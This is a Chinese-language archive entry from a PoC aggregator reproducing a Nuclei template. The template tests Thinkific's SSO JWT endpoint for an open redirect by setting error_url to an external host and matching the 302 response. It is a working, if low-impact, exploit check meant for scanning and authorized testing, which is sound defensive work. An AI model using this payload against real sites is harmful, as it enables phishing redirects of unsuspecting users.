---
title: 'thinkific-redirect: Thinkific - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Thinkific
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/thinkific-redirect.yaml
biupoc_url: https://poc.biu.life/ti/rwKnmN00NzF6-I1wvj-_SlDUxHAe6tjpiflVL2ytREJ13tNFAC2S6UfXoIaBe44U-xBluCzaW3-8
references:
- https://pentest-tools.com/vulnerabilities-exploits/thinkific-open-redirect_25845
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/thinkific-redirect.yaml
- https://support.thinkific.com/hc/en-us/articles/360030361394-Home-Page-Redirects
- https://support.thinkific.com/hc/en-us/articles/360041032733-How-to-Redirect-Your-Product-Landing-Page
- https://owasp.org/www-community/attacks/open_redirect
---

# thinkific-redirect: Thinkific - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rwKnmN00NzF6-I1wvj-_SlDUxHAe6tjpiflVL2ytREJ13tNFAC2S6UfXoIaBe44U-xBluCzaW3-8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Thinkific
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Thinkific contains an open redirect vulnerability via the http://interact.sh URL. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: thinkific-redirect

info:
  name: Thinkific - Open Redirect
  author: Gal Nagli
  severity: medium
  description: Thinkific contains an open redirect vulnerability via the http://interact.sh URL. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://gitlab.austinoneil.com/aoneil/bb-automation/-/blob/master/tools/nuclei-templates/vulnerabilities/other/thinkific-redirect.yaml
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    max-request: 1
  tags: redirect,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/sso/v2/sso/jwt?error_url=http://interact.sh"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 302

      - type: word
        words:
          - "<a href=\"http://interact.sh?kind=jwt&message=Nil+JSON+web+token\""
        condition: or
        part: body
# digest: 4b0a00483046022100c1d78b58050839484346ff0d310c897a3c6e991b59d0766cb81dd9c28b06a953022100ebc10d0519e7367e25fadaf9e78926770274d0b354d6d62c3a3dc7501b828195:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_thinkific-redirect-thinkific-open-redirect.yaml`](../../pocs/2025/2025_thinkific-redirect-thinkific-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/thinkific-redirect.yaml
- https://pentest-tools.com/vulnerabilities-exploits/thinkific-open-redirect_25845
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/thinkific-redirect.yaml
- https://support.thinkific.com/hc/en-us/articles/360030361394-Home-Page-Redirects
- https://support.thinkific.com/hc/en-us/articles/360041032733-How-to-Redirect-Your-Product-Landing-Page
- https://owasp.org/www-community/attacks/open_redirect
